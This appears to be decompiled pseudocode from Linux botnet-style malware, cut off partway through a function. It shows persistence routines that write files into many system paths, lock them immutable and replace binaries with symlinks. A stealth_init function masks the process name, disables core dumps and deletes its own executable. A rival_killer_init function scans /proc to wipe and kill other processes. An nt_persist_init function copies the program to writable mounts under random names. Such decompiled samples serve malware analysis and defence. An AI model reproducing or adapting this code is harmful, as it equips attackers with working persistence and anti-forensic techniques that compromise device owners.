      (*local_48)(puVar15 + -0x6d2c,PTR_DAT_0008ffd0 + -0x62d0,local_44 + -0x6d58);
      lock_immutable((undefined4 *)((int)local_40 + -0x6d6c));
      local_44 = (code *)PTR_DAT_0008ffd0;
      nd_write(PTR_DAT_0008ffd0 + -0x6c8c,PTR_DAT_0008ffd0 + -0x6d18);
      (*local_48)(puVar15 + -0x6d2c,puVar16 + -0x6d20,PTR_DAT_0008ffd0 + -0x6c78);
      lock_immutable(local_44 + -0x6c8c);
      snprintf(acStack_2fd0,0x400,PTR_DAT_0008ffd0 + -0x6c60,puVar10,puVar10);
      local_44 = (code *)PTR_DAT_0008ffd0;
      nd_write(PTR_DAT_0008ffd0 + -0x6bd8,acStack_2fd0);
      (*local_48)(puVar15 + -0x6d2c,puVar16 + -0x6d20,PTR_DAT_0008ffd0 + -0x6bc4);
      lock_immutable(local_44 + -0x6bd8);
      nd_ensure_dir(PTR_DAT_0008ffd0 + -0x6bac);
      snprintf(acStack_7d0,600,PTR_DAT_0008ffd0 + -0x6b94,puVar10);
      nd_write(PTR_DAT_0008ffd0 + -0x6b6c,acStack_7d0);
    }
    snprintf(acStack_2fd0,0x400,PTR_DAT_0008ffd0 + -0x6b44,puVar10);
    nd_ensure_dir(PTR_DAT_0008ffd0 + -0x6a2c);
    puVar15 = PTR_DAT_0008ffd0;
    nd_write(PTR_DAT_0008ffd0 + -0x6a0c,acStack_2fd0);
    chmod(puVar15 + -0x6a0c,0x1ed);
    lock_immutable(puVar15 + -0x6a0c);
    snprintf(acStack_2fd0,0x1040,PTR_DAT_0008ffd0 + -0x69d8,puVar2 + -0x7d94);
    nd_ensure_dir(PTR_DAT_0008ffd0 + -0x69c4);
    puVar15 = PTR_DAT_0008ffd0;
    nd_write(PTR_DAT_0008ffd0 + -0x69b8,acStack_2fd0);
    chmod(puVar15 + -0x69b8,0x180);
    lock_immutable(puVar15 + -0x69b8);
    snprintf(acStack_7d0,0x400,PTR_DAT_0008ffd0 + -0x6998,puVar10,puVar10);
    nd_ensure_dir(PTR_DAT_0008ffd0 + -0x6944);
    piVar12 = (int *)(PTR_PTR_0008ff24 + -0x4b8);
    while( true ) {
      pcVar6 = (code *)*piVar12;
      piVar12 = piVar12 + 1;
      if (pcVar6 == (code *)0x0) break;
      local_48 = pcVar6;
      nd_write(pcVar6,acStack_7d0);
      chmod((char *)local_48,0x1ed);
      lock_immutable(local_48);
    }
    nd_ensure_dir(PTR_DAT_0008ffd0 + -0x6930);
    nd_ensure_dir(PTR_DAT_0008ffd0 + -0x6920);
    puVar15 = puVar10;
    puVar16 = puVar10;
    snprintf((char *)&local_fd0,0x800,PTR_DAT_0008ffd0 + -0x6904,puVar10,puVar10,puVar10);
    piVar12 = (int *)(PTR_PTR_0008ff24 + -0x4d0);
    while( true ) {
      puVar1 = PTR_DAT_0008ffd0;
      pcVar6 = (code *)*piVar12;
      piVar12 = piVar12 + 1;
      if (pcVar6 == (code *)0x0) break;
      local_48 = pcVar6;
      nd_write(pcVar6,&local_fd0);
      chmod((char *)local_48,0x180);
      lock_immutable(local_48);
    }
    local_44 = (code *)(PTR_LAB_00090124 + -0x23dc);
    iVar4 = nd_already_in(PTR_DAT_0008ffd0 + -0x68dc,puVar10);
    if (iVar4 == 0) {
      snprintf(acStack_2fd0,0x1040,PTR_DAT_0008ffd0 + -0x68cc,puVar2 + -0x7d94,puVar15,puVar16);
      unlock_immutable(puVar1 + -0x68dc);
      iVar4 = open(puVar1 + -0x68dc,0x109,0x1ed);
      if (-1 < iVar4) {
        sVar5 = strlen(acStack_2fd0);
        write(iVar4,acStack_2fd0,sVar5);
        close(iVar4);
      }
      lock_immutable(puVar1 + -0x68dc);
    }
    snprintf(acStack_2fd0,0x200,PTR_DAT_0008ffd0 + -0x68c4,puVar10,puVar10,puVar16);
    nd_ensure_dir(PTR_DAT_0008ffd0 + -0x689c);
    nd_ensure_dir(PTR_DAT_0008ffd0 + -0x688c);
    nd_ensure_dir(PTR_DAT_0008ffd0 + -0x6870);
    nd_ensure_dir(PTR_DAT_0008ffd0 + -0x6858);
    nd_ensure_dir(PTR_DAT_0008ffd0 + -0x6844);
    for (piVar12 = (int *)(PTR_PTR_0008ff24 + -0x544); pcVar6 = (code *)*piVar12,
        pcVar6 != (code *)0x0; piVar12 = piVar12 + 1) {
      local_48 = pcVar6;
      iVar4 = (*local_44)(pcVar6,puVar10);
      if (iVar4 == 0) {
        nd_write(local_48,acStack_2fd0);
        chmod((char *)local_48,0x1a4);
        lock_immutable(local_48);
      }
    }
    snprintf(acStack_2fd0,0x578,PTR_DAT_0008ffd0 + -0x6838,puVar10,puVar10,puVar10);
    puVar2 = PTR_DAT_0008ffd0;
    nd_write(PTR_DAT_0008ffd0 + -0x6740,acStack_2fd0);
    chmod(puVar2 + -0x6740,0x1ed);
    lock_immutable(puVar2 + -0x6740);
    pcVar6 = (code *)(PTR_PTR_0008ff24 + -0x56c);
    while( true ) {
      local_48 = *(code **)pcVar6;
      if (local_48 == (code *)0x0) break;
      local_40 = (code *)((int)pcVar6 + 4);
      unlink((char *)local_48);
      symlink(puVar2 + -0x6740,(char *)local_48);
      pcVar6 = local_40;
    }
    local_38 = (code *)PTR_DAT_0008ffd0;
    local_48 = (code *)(PTR_LAB_00090124 + -0xf78);
    nd_run3(puVar2 + -0x6740,PTR_DAT_0008ffd0 + -0x6d20,0);
    puVar15 = PTR_DAT_0008ffd0;
    iVar4 = (*local_44)(PTR_DAT_0008ffd0 + -0x6720,puVar10);
    if (iVar4 == 0) {
      snprintf(acStack_2fd0,0x200,PTR_DAT_0008ffd0 + -0x6710,puVar10);
      unlock_immutable(puVar15 + -0x6720);
      local_40 = (code *)open(puVar15 + -0x6720,0x109,0x1a4);
      if (-1 < (int)local_40) {
        sVar5 = strlen(acStack_2fd0);
        write((int)local_40,acStack_2fd0,sVar5);
        close((int)local_40);
      }
      lock_immutable(puVar15 + -0x6720);
    }
    snprintf(acStack_2fd0,800,PTR_DAT_0008ffd0 + -0x6700,puVar10,puVar10,puVar10,puVar10,puVar10);
    nd_ensure_dir(PTR_DAT_0008ffd0 + -0x6618);
    puVar15 = PTR_DAT_0008ffd0;
    nd_write(PTR_DAT_0008ffd0 + -0x6604,acStack_2fd0);
    lock_immutable(puVar15 + -0x6604);
    snprintf(acStack_2fd0,600,PTR_DAT_0008ffd0 + -0x65d8,puVar10,puVar10);
    piVar13 = (int *)(PTR_PTR_0008ff24 + -0x5b0);
    local_3c = (int *)(PTR_PTR_0008ff24 + -0x594);
    piVar12 = piVar13;
    do {
      local_40 = (code *)piVar12;
      nd_ensure_dir(*piVar12);
      piVar12 = (int *)((int)local_40 + 4);
    } while (piVar12 != local_3c);
    while( true ) {
      piVar12 = (int *)*piVar13;
      piVar13 = piVar13 + 1;
      if (piVar12 == (int *)0x0) break;
      local_40 = (code *)piVar12;
      nd_write(piVar12,acStack_2fd0);
      chmod((char *)local_40,0x1ed);
      lock_immutable(local_40);
    }
    local_3c = (int *)PTR_DAT_0008ffd0;
    snprintf((char *)&local_fd0,600,PTR_DAT_0008ffd0 + -0x6584,puVar10,puVar10);
    nd_ensure_dir(PTR_DAT_0008ffd0 + -0x6564);
    puVar15 = PTR_DAT_0008ffd0;
    nd_write(PTR_DAT_0008ffd0 + -0x6554,&local_fd0);
    chmod(puVar15 + -0x6554,0x1ed);
    lock_immutable(puVar15 + -0x6554);
    local_34 = PTR_DAT_0008ffd0 + -0x6530;
    local_30 = PTR_DAT_0008ffd0 + -0x6528;
    local_40 = (code *)PTR_DAT_0008ffd0;
    puVar14 = (undefined4 *)(PTR_PTR_0008ff24 + -0x5cc);
    while( true ) {
      pcVar7 = (char *)*puVar14;
      if (pcVar7 == (char *)0x0) break;
      local_2c = puVar14 + 1;
      nd_ensure_dir(pcVar7);
      snprintf(acStack_2fd0,600,local_34,pcVar7);
      snprintf(acStack_7d0,300,local_30,puVar10);
      nd_write(acStack_2fd0,acStack_7d0);
      chmod(acStack_2fd0,0x1ed);
      lock_immutable(acStack_2fd0);
      unlink((char *)(local_40 + -0x6514));
      symlink(pcVar7,(char *)(local_40 + -0x6514));
      puVar14 = local_2c;
    }
    nd_ensure_dir(PTR_DAT_0008ffd0 + -0x64f4);
    puVar15 = PTR_DAT_0008ffd0;
    local_40 = (code *)PTR_DAT_0008ffd0;
    nd_write(PTR_DAT_0008ffd0 + -0x64b8,PTR_DAT_0008ffd0 + -0x64d0);
    lock_immutable(puVar15 + -0x64b8);
    nd_ensure_dir(PTR_DAT_0008ffd0 + -0x6490);
    puVar15 = PTR_DAT_0008ffd0;
    nd_write(PTR_DAT_0008ffd0 + -0x6448,PTR_DAT_0008ffd0 + -0x6480);
    lock_immutable(puVar15 + -0x6448);
    puVar15 = puVar10;
    snprintf((char *)&local_fd0,400,PTR_DAT_0008ffd0 + -0x6428,puVar10,puVar10);
    pcVar7 = PTR_DAT_0008ffd0 + -0x6400;
    for (puVar14 = (undefined4 *)(PTR_PTR_0008ff24 + -0x5ec); pcVar8 = (char *)*puVar14,
        pcVar8 != (char *)0x0; puVar14 = puVar14 + 1) {
      local_34 = pcVar8;
      local_30 = pcVar7;
      iVar4 = __stat_time64(pcVar8,acStack_7d0);
      pcVar8 = local_34;
      pcVar7 = local_30;
      if ((iVar4 == 0) && ((local_7b8 & 0xf000) == 0x4000)) {
        local_34 = local_30;
        snprintf(acStack_2fd0,600,local_30,pcVar8,puVar15);
        nd_write(acStack_2fd0,&local_fd0);
        chmod(acStack_2fd0,0x1ed);
        lock_immutable(acStack_2fd0);
        pcVar7 = local_34;
      }
    }
    iVar4 = __stat_time64(PTR_DAT_0008ffd0 + -0x63e8,acStack_7d0);
    if ((iVar4 == 0) && ((local_7b8 & 0xf000) == 0x4000)) {
      snprintf(acStack_2fd0,700,PTR_DAT_0008ffd0 + -0x63d4,puVar10,puVar15);
      puVar15 = PTR_DAT_0008ffd0;
      nd_write(PTR_DAT_0008ffd0 + -0x6318,acStack_2fd0);
      chmod(puVar15 + -0x6318,0x1a4);
      lock_immutable(puVar15 + -0x6318);
    }
    puVar15 = PTR_DAT_0008ffd0;
    local_34 = PTR_DAT_0008ffd0;
    (*local_48)(PTR_DAT_0008ffd0 + -0x62c4,PTR_DAT_0008ffd0 + -0x62c8,PTR_DAT_0008ffd0 + -0x62f8);
    (*local_48)(puVar15 + -0x62c4,local_34 + -0x62c8,PTR_DAT_0008ffd0 + -0x62bc);
    (*local_48)(puVar15 + -0x62c4,local_34 + -0x62c8,PTR_DAT_0008ffd0 + -0x628c);
    (*local_48)(puVar15 + -0x62c4,PTR_DAT_0008ffd0 + -0x627c,0);
    __pid = fork();
    if (__pid == 0) {
      pcVar6 = (code *)open(PTR_s__v__121____Not_A_Brand__v__99__0008fe90 + -0x2b80,1);
      if (-1 < (int)pcVar6) {
        local_48 = pcVar6;
        dup2((int)pcVar6,1);
        dup2((int)local_48,2);
        close((int)local_48);
      }
      execlp(PTR_DAT_0008ffd0 + -0x626c,PTR_DAT_0008ffd0 + -0x626c,PTR_DAT_0008ffd0 + -0x6274,0);
      _exit(0x7f);
    }
    if (0 < __pid) {
      local_fd0 = 0;
      waitpid(__pid,&local_fd0,0);
      if (local_fd0._2_1_ == '\0' && (local_fd0 & 0x7f) == 0) {
        snprintf(acStack_2fd0,0x4b0,PTR_DAT_0008ffd0 + -0x6260,puVar10);
        (*local_48)(PTR_DAT_0008ffd0 + -0x6250,PTR_DAT_0008ffd0 + -0x6258,acStack_2fd0);
      }
    }
    nd_ensure_dir(PTR_DAT_0008ffd0 + -0x6244);
    snprintf(acStack_7d0,800,PTR_DAT_0008ffd0 + -0x6230,puVar10,puVar10);
    puVar15 = PTR_DAT_0008ffd0;
    nd_write(PTR_DAT_0008ffd0 + -0x61fc,acStack_7d0);
    lock_immutable(puVar15 + -0x61fc);
    nd_ensure_dir(PTR_DAT_0008ffd0 + -0x61e0);
    snprintf((char *)&local_fd0,800,PTR_DAT_0008ffd0 + -0x61cc,puVar10);
    puVar15 = PTR_DAT_0008ffd0;
    nd_write(PTR_DAT_0008ffd0 + -0x60fc,&local_fd0);
    chmod(puVar15 + -0x60fc,0x1a4);
    nd_ensure_dir(PTR_DAT_0008ffd0 + -0x60dc);
    snprintf(acStack_1dc,400,PTR_DAT_0008ffd0 + -0x60c8,puVar10);
    nd_write(PTR_DAT_0008ffd0 + -0x6094,acStack_1dc);
    nd_ensure_dir(PTR_DAT_0008ffd0 + -0x6074);
    snprintf(acStack_3d0,500,PTR_DAT_0008ffd0 + -0x6060,puVar10);
    puVar15 = PTR_DAT_0008ffd0;
    nd_write(PTR_DAT_0008ffd0 + -0x5fbc,acStack_3d0);
    chmod(puVar15 + -0x5fbc,0x1a4);
    snprintf(acStack_2fd0,800,(char *)((int)local_3c + -0x6584),puVar10,puVar10);
    nd_ensure_dir(PTR_DAT_0008ffd0 + -0x5f9c);
    puVar15 = PTR_DAT_0008ffd0;
    nd_write(PTR_DAT_0008ffd0 + -0x5f8c,acStack_2fd0);
    chmod(puVar15 + -0x5f8c,0x1ed);
    nd_ensure_dir(PTR_DAT_0008ffd0 + -0x5f70);
    snprintf((char *)&local_fd0,500,PTR_DAT_0008ffd0 + -0x5f5c,puVar10);
    puVar15 = PTR_DAT_0008ffd0;
    nd_write(PTR_DAT_0008ffd0 + -0x5f00,&local_fd0);
    lock_immutable(puVar15 + -0x5f00);
    nd_ensure_dir(PTR_DAT_0008ffd0 + -0x5ed4);
    snprintf(acStack_2fd0,500,PTR_DAT_0008ffd0 + -0x5eb8,puVar10);
    puVar15 = PTR_DAT_0008ffd0;
    nd_write(PTR_DAT_0008ffd0 + -0x5e3c,acStack_2fd0);
    (*local_48)(PTR_DAT_0008ffd0 + -0x6d2c,local_38 + -0x6d20,puVar15 + -0x5e3c);
    snprintf(acStack_2fd0,800,PTR_DAT_0008ffd0 + -0x5e08,puVar10);
    puVar15 = PTR_DAT_0008ffd0;
    nd_write(PTR_DAT_0008ffd0 + -0x5d7c,acStack_2fd0);
    chmod(puVar15 + -0x5d7c,0x1ed);
    lock_immutable(puVar15 + -0x5d7c);
    nd_ensure_dir(PTR_DAT_0008ffd0 + -0x5d60);
    puVar15 = PTR_DAT_0008ffd0;
    nd_write(PTR_DAT_0008ffd0 + -0x5d38,PTR_DAT_0008ffd0 + -0x5d4c);
    lock_immutable(puVar15 + -0x5d38);
    nd_ensure_dir(PTR_DAT_0008ffd0 + -0x5d0c);
    snprintf((char *)&local_fd0,500,PTR_DAT_0008ffd0 + -0x5cfc,puVar10);
    puVar15 = PTR_DAT_0008ffd0;
    nd_write(PTR_DAT_0008ffd0 + -0x5ce4,&local_fd0);
    lock_immutable(puVar15 + -0x5ce4);
    nd_ensure_dir(PTR_DAT_0008ffd0 + -0x5cbc);
    snprintf(acStack_2fd0,400,PTR_DAT_0008ffd0 + -0x5ca8,puVar10,puVar10);
    puVar15 = PTR_DAT_0008ffd0;
    nd_write(PTR_DAT_0008ffd0 + -0x5c34,acStack_2fd0);
    lock_immutable(puVar15 + -0x5c34);
    nd_ensure_dir(PTR_DAT_0008ffd0 + -0x5c10);
    puVar15 = PTR_DAT_0008ffd0;
    snprintf((char *)&local_fd0,400,PTR_DAT_0008ffd0 + -0x6528,puVar10);
    local_38 = (code *)PTR_DAT_0008ffd0;
    nd_write(PTR_DAT_0008ffd0 + -0x5bfc,&local_fd0);
    chmod((char *)(local_38 + -0x5bfc),0x1ed);
    nd_ensure_dir(PTR_DAT_0008ffd0 + -0x5bd4);
    snprintf(acStack_2fd0,400,puVar15 + -0x6528,puVar10);
    puVar15 = PTR_DAT_0008ffd0;
    nd_write(PTR_DAT_0008ffd0 + -0x5bb0,acStack_2fd0);
    chmod(puVar15 + -0x5bb0,0x1ed);
    nd_ensure_dir(PTR_DAT_0008ffd0 + -0x5b88);
    nd_write(PTR_DAT_0008ffd0 + -0x5b50,PTR_DAT_0008ffd0 + -0x5b5c);
    nd_write(PTR_DAT_0008ffd0 + -0x5b20,local_40 + -0x64d0);
    snprintf(acStack_2fd0,0x200,PTR_DAT_0008ffd0 + -0x5af0,puVar10);
    local_38 = (code *)(PTR_LAB_00090124 + -0x1a8c);
    for (local_40 = (code *)(PTR_PTR_0008ff24 + -0x608); pcVar7 = *(char **)local_40,
        pcVar7 != (char *)0x0; local_40 = local_40 + 4) {
      iVar4 = (*local_44)(pcVar7,puVar10);
      if (iVar4 == 0) {
        (*local_38)(pcVar7);
        local_34 = (char *)open(pcVar7,0x109,0x1a4);
        if (-1 < (int)local_34) {
          sVar5 = strlen(acStack_2fd0);
          write((int)local_34,acStack_2fd0,sVar5);
          close((int)local_34);
        }
        lock_immutable(pcVar7);
      }
    }
    puVar15 = puVar10;
    snprintf(acStack_7d0,400,(char *)((int)local_3c + -0x6584),puVar10,puVar10);
    piVar12 = (int *)(PTR_PTR_0008ff24 + -0x624);
    pcVar6 = (code *)(PTR_DAT_0008ffd0 + -0x5ac8);
    while( true ) {
      iVar4 = *piVar12;
      piVar12 = piVar12 + 1;
      if (iVar4 == 0) break;
      local_44 = (code *)iVar4;
      local_40 = pcVar6;
      nd_ensure_dir(iVar4);
      pcVar6 = local_44;
      local_44 = local_40;
      snprintf(acStack_2fd0,0x200,(char *)local_40,pcVar6,puVar15);
      nd_write(acStack_2fd0,acStack_7d0);
      chmod(acStack_2fd0,0x1ed);
      pcVar6 = local_44;
    }
    pcVar8 = PTR_DAT_0008ffd0 + -0x5aac;
    pcVar7 = PTR_DAT_0008ffd0 + -0x5a98;
    pcVar6 = (code *)(PTR_PTR_0008ff24 + -0x634);
    while( true ) {
      pcVar9 = *(code **)pcVar6;
      if (pcVar9 == (code *)0x0) break;
      local_44 = pcVar9;
      local_40 = pcVar6 + 4;
      nd_ensure_dir(pcVar9);
      snprintf(acStack_2fd0,0x200,pcVar8,local_44,puVar15);
      snprintf((char *)&local_fd0,400,pcVar7,puVar10);
      nd_write(acStack_2fd0,&local_fd0);
      pcVar6 = local_40;
    }
    iVar4 = __stat_time64(PTR_DAT_0008ffd0 + -0x6fd8,acStack_2fd0);
    if (iVar4 == 0) {
      local_fd0 = local_2f68;
      local_fcc = local_2f64;
      local_fc0 = local_2f58;
      local_fbc = local_2f54;
      local_44 = (code *)(PTR_LAB_00090124 + -0x1a8c);
      local_fc8 = 0;
      local_fc4 = 0;
      local_fb8 = 0;
      local_fb4 = 0;
      pcVar6 = (code *)(PTR_PTR_0008ff24 + -0x694);
      while( true ) {
        iVar4 = *(int *)pcVar6;
        if (iVar4 == 0) break;
        local_40 = pcVar6 + 4;
        (*local_44)(iVar4);
        __utimensat_time64(0xffffff9c,iVar4,&local_fd0,0);
        lock_immutable(iVar4);
        pcVar6 = local_40;
      }
    }
    nd_ensure_dir(PTR_DAT_0008ffd0 + -0x5a8c);
    snprintf(acStack_2fd0,400,PTR_DAT_0008ffd0 + -0x5a7c,puVar10);
    nd_write(PTR_DAT_0008ffd0 + -0x5a48,acStack_2fd0);
    nd_ensure_dir(PTR_DAT_0008ffd0 + -0x5a20);
    nd_write(PTR_DAT_0008ffd0 + -0x59e8,PTR_DAT_0008ffd0 + -0x5a08);
    nd_ensure_dir(PTR_DAT_0008ffd0 + -0x59bc);
    snprintf(acStack_2fd0,400,PTR_DAT_0008ffd0 + -0x599c,puVar10);
    nd_write(PTR_DAT_0008ffd0 + -0x5978,acStack_2fd0);
    nd_ensure_dir(PTR_DAT_0008ffd0 + -0x5944);
    snprintf(acStack_2fd0,400,PTR_DAT_0008ffd0 + -0x5938,puVar10);
    nd_write(PTR_DAT_0008ffd0 + -0x5918,acStack_2fd0);
    snprintf(acStack_2fd0,600,PTR_DAT_0008ffd0 + -0x5900,puVar10);
    nd_write(puVar2 + -0x6740,acStack_2fd0);
    chmod(puVar2 + -0x6740,0x1ed);
    lock_immutable(puVar2 + -0x6740);
    (*local_48)(PTR_DAT_0008ffd0 + -0x5874,PTR_DAT_0008ffd0 + -0x5878,PTR_DAT_0008ffd0 + -0x5be8);
    nd_ensure_dir(PTR_DAT_0008ffd0 + -0x5868);
    snprintf((char *)&local_fd0,600,PTR_DAT_0008ffd0 + -0x5854,puVar10);
    puVar2 = PTR_DAT_0008ffd0;
    nd_write(PTR_DAT_0008ffd0 + -0x57ec,&local_fd0);
    chmod(puVar2 + -0x57ec,0x1ed);
    nd_ensure_dir(PTR_DAT_0008ffd0 + -0x57c4);
    snprintf(acStack_2fd0,800,PTR_DAT_0008ffd0 + -0x57ac,puVar10);
    nd_write(PTR_DAT_0008ffd0 + -0x5640,acStack_2fd0);
    snprintf(acStack_2fd0,400,PTR_DAT_0008ffd0 + -0x560c,puVar10);
    puVar2 = PTR_DAT_0008ffd0;
    nd_write(PTR_DAT_0008ffd0 + -0x5598,acStack_2fd0);
    chmod(puVar2 + -0x5598,0x1ed);
  }
  return;
}

// ---- stealth_init @ 00038454 ----
void stealth_init(void)

{
  uint uVar1;
  FILE *__stream;
  rlimit64 local_18;
  
  uVar1 = get_pseudo_random();
  prctl(0xf,*(undefined4 *)(PTR_g_hide_proc_names_000901d8 + (uVar1 % 0xb + 0xf) * 4));
  local_18.rlim_cur._4_4_ = 0;
  local_18.rlim_max._4_4_ = 0;
  local_18.rlim_cur._0_4_ = 0;
  local_18.rlim_max._0_4_ = 0;
  setrlimit(RLIMIT_CORE,&local_18);
  __stream = fopen64(PTR_DAT_0008ffd0 + -0x6f5c,PTR_DAT_0008ffd0 + -0x6f60);
  if (__stream != (FILE *)0x0) {
    fputs(PTR_DAT_0008ffd0 + -0x5574,__stream);
    fclose(__stream);
  }
  mlockall(3);
  unlink(PTR_s__v__121____Not_A_Brand__v__99__0008fe90 + -0x2a90);
  return;
}

// ---- whitelist_self_pid @ 00038578 ----

void whitelist_self_pid(int param_1)

{
  int iVar1;
  int *piVar2;
  int *piVar3;
  int iVar4;
  int iVar5;
  
  iVar4 = 0;
  if (1 < param_1) {
    iVar1 = *(int *)(PTR_PTR_0008ff24 + 0x705c);
    piVar2 = (int *)(PTR_PTR_0008ff24 + 0x7060);
    piVar3 = piVar2;
    for (; iVar4 < iVar1; iVar4 = iVar4 + 1) {
      iVar5 = *piVar3;
      piVar3 = piVar3 + 1;
      if (param_1 == iVar5) {
        return;
      }
    }
    if (iVar1 != 0x40) {
      *(int *)(PTR_PTR_0008ff24 + 0x705c) = iVar1 + 1;
      piVar2[iVar1] = param_1;
    }
  }
  return;
}

// ---- rival_killer_init @ 000385ec ----

void rival_killer_init(void)

{
  __pid_t _Var1;
  int iVar2;
  DIR *__dirp;
  dirent64 *pdVar3;
  int iVar4;
  undefined4 uVar5;
  code *pcVar6;
  pthread_t local_20;
  pthread_t local_1c;
  
  _Var1 = fork();
  if ((_Var1 < 1) && (_Var1 != -1)) {
    setsid();
    _Var1 = getpid();
    whitelist_self_pid(_Var1);
    _Var1 = getppid();
    whitelist_self_pid(_Var1);
    get_self_path();
    killer_prepare_scan();
    iVar2 = pthread_create(&local_1c,(pthread_attr_t *)0x0,
                           (__start_routine *)(PTR_LAB_00090124 + 0x924),(void *)0x0);
    if (iVar2 == 0) {
      pthread_detach(local_1c);
    }
    iVar2 = pthread_create(&local_20,(pthread_attr_t *)0x0,
                           (__start_routine *)(PTR_LAB_00090124 + 0x3be4),(void *)0x0);
    if (iVar2 == 0) {
      pthread_detach(local_20);
    }
    do {
      __dirp = opendir(PTR_s__v__121____Not_A_Brand__v__99__0008fe90 + -0x2918);
      if (__dirp == (DIR *)0x0) {
        uVar5 = 1;
        pcVar6 = (code *)PTR_sleep_0008ff14;
      }
      else {
        while (pdVar3 = readdir64(__dirp), pdVar3 != (dirent64 *)0x0) {
          if (((((byte)(pdVar3->d_name[0] - 0x31U) < 9) && (iVar2 = atoi(pdVar3->d_name), 1 < iVar2)
               ) && (_Var1 = getpid(), _Var1 != iVar2)) &&
             (((_Var1 = getppid(), _Var1 != iVar2 && (iVar4 = ntk_ring_has(iVar2), iVar4 == 0)) &&
              (iVar4 = ntk_inspect_pid(), iVar4 != 0)))) {
            ntk_wipe_exe(iVar2);
            ntk_kill_everything(iVar2);
            ntk_ring_add(iVar2);
          }
        }
        closedir(__dirp);
        ntk_shadow_sweep();
        uVar5 = 200000;
        pcVar6 = (code *)PTR_usleep_00090084;
      }
      (*pcVar6)(uVar5);
    } while( true );
  }
  return;
}

// ---- sys_duplicate_running @ 00038910 ----

undefined4 sys_duplicate_running(void)

{
  ssize_t sVar1;
  __pid_t _Var2;
  __pid_t _Var3;
  DIR *__dirp;
  dirent64 *pdVar4;
  int __pid;
  int iVar5;
  __pid_t _Var6;
  undefined4 uVar7;
  undefined4 *puVar8;
  char acStack_2070 [4096];
  char acStack_1070 [4096];
  char local_70 [64];
  code *local_30;
  
  sVar1 = readlink(PTR_s__v__121____Not_A_Brand__v__99__0008fe90 + -0x2a90,acStack_1070,0xfff);
  if (0 < sVar1) {
    acStack_1070[sVar1] = '\0';
    _Var2 = getpid();
    _Var3 = getpgrp();
    __dirp = opendir(PTR_s__v__121____Not_A_Brand__v__99__0008fe90 + -0x2918);
    if (__dirp != (DIR *)0x0) {
      local_30 = (code *)(PTR_LAB_00090124 + 0x1ea8);
LAB_00038a10:
      do {
        do {
          pdVar4 = readdir64(__dirp);
          uVar7 = 0;
          if (pdVar4 == (dirent64 *)0x0) {
LAB_00038a2c:
            closedir(__dirp);
            return uVar7;
          }
        } while ((((8 < (byte)(pdVar4->d_name[0] - 0x31U)) ||
                  (__pid = atoi(pdVar4->d_name), __pid < 2)) || (_Var2 == __pid)) ||
                (((iVar5 = (*local_30)(__pid,acStack_2070), iVar5 == 0 ||
                  (iVar5 = strcmp(acStack_2070,acStack_1070), iVar5 != 0)) ||
                 ((_Var6 = getpgid(__pid), _Var6 == -1 || (_Var3 == _Var6))))));
        read_comm_by_pid(__pid,local_70,0x40);
        if (local_70[0] == '\0') {
LAB_00038b50:
          iVar5 = 0xc;
LAB_00038b58:
          if (iVar5 == 0) goto LAB_00038b84;
          if (_Var2 != __pid) goto code_r0x00038b68;
          goto LAB_00038a10;
        }
        iVar5 = strcmp(local_70,PTR_DAT_0008ffd0 + -0x63dc);
        if (iVar5 != 0) {
          puVar8 = (undefined4 *)(PTR_PTR_0008ff24 + -0x870);
          do {
            if ((char *)*puVar8 == (char *)0x0) goto LAB_00038b50;
            iVar5 = strcmp(local_70,(char *)*puVar8);
            puVar8 = puVar8 + 1;
          } while (iVar5 != 0);
        }
      } while( true );
    }
  }
  return 0;
code_r0x00038b68:
  __pid = ntk_ppid(__pid);
  iVar5 = iVar5 + -1;
  if (__pid < 2) {
LAB_00038b84:
    uVar7 = 1;
    goto LAB_00038a2c;
  }
  goto LAB_00038b58;
}

// ---- nt_persist_init @ 00038bb0 ----

void nt_persist_init(void)

{
  undefined *puVar1;
  undefined *puVar2;
  ssize_t sVar3;
  char *pcVar4;
  int iVar5;
  size_t sVar6;
  undefined1 *puVar7;
  __pid_t _Var8;
  undefined4 *puVar9;
  char *pcVar10;
  char acStack_25e0 [4096];
  char acStack_15e0 [4096];
  statvfs64 asStack_5e0 [7];
  char acStack_324 [512];
  char acStack_124 [100];
  statvfs64 sStack_c0;
  undefined1 auStack_60 [24];
  undefined1 auStack_48 [24];
  undefined1 *local_30;
  
  sVar3 = readlink(PTR_s__v__121____Not_A_Brand__v__99__0008fe90 + -0x2a90,acStack_15e0,0xfff);
  if (sVar3 < 1) {
    return;
  }
  acStack_15e0[sVar3] = '\0';
  pcVar4 = strstr(acStack_15e0,PTR_DAT_0008ffd0 + -0x76a4);
  pcVar10 = acStack_15e0;
  if (((((pcVar4 == (char *)0x0) &&
        (pcVar4 = strstr(acStack_15e0,PTR_DAT_0008ffd0 + -0x76b0), pcVar4 == (char *)0x0)) &&
       (pcVar4 = strstr(acStack_15e0,PTR_DAT_0008ffd0 + -0x7698), pcVar4 == (char *)0x0)) &&
      ((pcVar4 = strstr(acStack_15e0,PTR_DAT_0008ffd0 + -0x76cc), pcVar4 == (char *)0x0 &&
       (pcVar4 = strstr(acStack_15e0,PTR_DAT_0008ffd0 + -0x76c8), pcVar4 == (char *)0x0)))) &&
     ((pcVar4 = strstr(acStack_15e0,PTR_DAT_0008ffd0 + -0x76ac), pcVar4 == (char *)0x0 &&
      (pcVar4 = strstr(acStack_15e0,PTR_DAT_0008ffd0 + -0x556c),
      puVar1 = PTR_s__v__121____Not_A_Brand__v__99__0008fe90, pcVar4 == (char *)0x0)))) {
    puVar9 = (undefined4 *)(PTR_PTR_0008ff24 + -0x88c);
    do {
      while( true ) {
        puVar2 = PTR_DAT_0008ffd0;
        pcVar10 = (char *)*puVar9;
        if (pcVar10 == (char *)0x0) {
          puVar9 = (undefined4 *)(PTR_PTR_0008ff24 + -0x898);
          goto LAB_00038d40;
        }
        iVar5 = statvfs(pcVar10,&sStack_c0);
        if ((iVar5 != 0) || ((sStack_c0.f_flag & 1) == 0)) break;
LAB_000391b8:
        puVar9 = puVar9 + 1;
      }
      iVar5 = access(pcVar10,2);
      puVar7 = auStack_48;
      if (iVar5 != 0) goto LAB_000391b8;
      ntk_randstr_constprop_0(puVar7);
      snprintf(acStack_25e0,0x1000,puVar1 + -0x2904,pcVar10,puVar7);
      iVar5 = ntk_copy_file(acStack_15e0,acStack_25e0);
      puVar9 = puVar9 + 1;
    } while (iVar5 == 0);
    snprintf(PTR_DAT_00090148 + -0x6d94,0x1000,PTR_DAT_0008ffd0 + -0x5494,acStack_25e0,puVar7);
    local_30 = auStack_60;
    ntk_randstr_constprop_0(local_30);
    snprintf(acStack_124,0x60,PTR_DAT_0008ffd0 + -0x5564,local_30);
    snprintf(acStack_324,0x200,PTR_DAT_0008ffd0 + -0x7624,acStack_124);
